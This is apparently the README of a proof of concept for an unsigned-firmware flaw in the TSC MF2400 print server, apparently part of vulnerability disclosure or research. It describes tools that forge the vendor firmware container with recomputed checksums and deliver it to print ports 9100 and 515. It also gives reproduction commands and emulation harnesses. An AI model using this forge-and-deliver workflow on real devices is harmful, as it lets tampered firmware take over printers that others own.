# B14-05 PoC — TSC MF2400 (MB4S) unsigned firmware update

All scripts use the Python standard library only (`unicorn` + `capstone` for the emulation helper, available in the
`iotverify` conda env on the analysis host). No vendor file is modified in place; everything is written to a copy.

| File | Purpose |
|---|---|
| `fuse_forge.py` | parse / verify / forge the `FuseMB4S` container: `info <file.NEW>`, `forge <orig.NEW> <out.NEW>` (patch 12 LZSS literals that decode to `Print Server`, recompute both additive sums), `badsum <orig.NEW> <out.NEW>` (same patch, stale sums), `decode <file.NEW> <out.bin>` |
| `send_fuse.py` | deliver a `.NEW` to a raw print port (`send_fuse.py <host> [port] forged.NEW`, or `--tiny [--bad-sum]` for a 68-byte test image). Not run against hardware |
| `emu_fuse_unicorn.py` | run the vendor updater (`0x2037BFF4` -> `0x2037C018`) from the unmodified decoded image under Unicorn: `emu_fuse_unicorn.py MB4S.bin --job --tiny a.NEW b.NEW ...` |
| `emu/run_vm.py`, `emu/timer.py`, `emu/ethernet.py` | full-system QEMU harness (qemu-system-arm `-M none -cpu arm926`), board peripherals driven over QMP/QTest/gdbstub; `emu/send_file.py` delivers a stream to forwarded ports 9100 / 515 |
| `forge_session.txt`, `unicorn_run.txt`, `qemu_fullsystem_run.txt` | real logs of the runs shown in the screenshots |
| `qemu_captures/` | raw captures of the full-system runs (QEMU command line, HTTP responses, Ethernet frame log, sender logs) |

## Reproduce

```sh
U=~/.conda/envs/iotverify/bin/python
unzip -q mf2400_ezd_a2.12a.1_0.zip -d work && cd work
$U ../fuse_forge.py info MB4S_VA2.12A.1_EZD.NEW
$U ../fuse_forge.py forge MB4S_VA2.12A.1_EZD.NEW forged.NEW        # accepted by the vendor updater
$U ../fuse_forge.py badsum MB4S_VA2.12A.1_EZD.NEW badsum.NEW       # control: " Fuse CheckSum Error"
$U ../fuse_forge.py decode MB4S_VA2.12A.1_EZD.NEW MB4S.bin         # 5,041,448-byte flat ARM image
$U ../emu_fuse_unicorn.py MB4S.bin --job --tiny MB4S_VA2.12A.1_EZD.NEW forged.NEW badsum.NEW

# full system (genuine image; for the tampered boot decode forged.NEW to MB4S.bin instead).
# run from a short scratch directory: the harness uses cwd-relative UNIX socket paths
mkdir -p fs/out/lan fs/_work/unpacked fs/_work/tmp && cp MB4S.bin fs/_work/unpacked/ && cp ../emu/*.py fs/ && cd fs
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH TMPDIR=$PWD/_work/tmp
$U run_vm.py lan && cat out/lan/curl1.out                        # DHCP + HTTP/1.1 200 Ok from the vendor web server
# live delivery through forwarded ports 9100 / 515 (badsum_tiny.NEW = `send_fuse.py --tiny --bad-sum` bytes saved to a file)
mkdir -p out/net2 && B14_OUT=out/net2 B14_TICKS=2700 B14_PL=. \
  B14_PLAN="500:raw:badsum_tiny.NEW,1100:curl:GET,1500:lpr:badsum_tiny.NEW,2150:curl:GET" $U run_vm.py lan
```
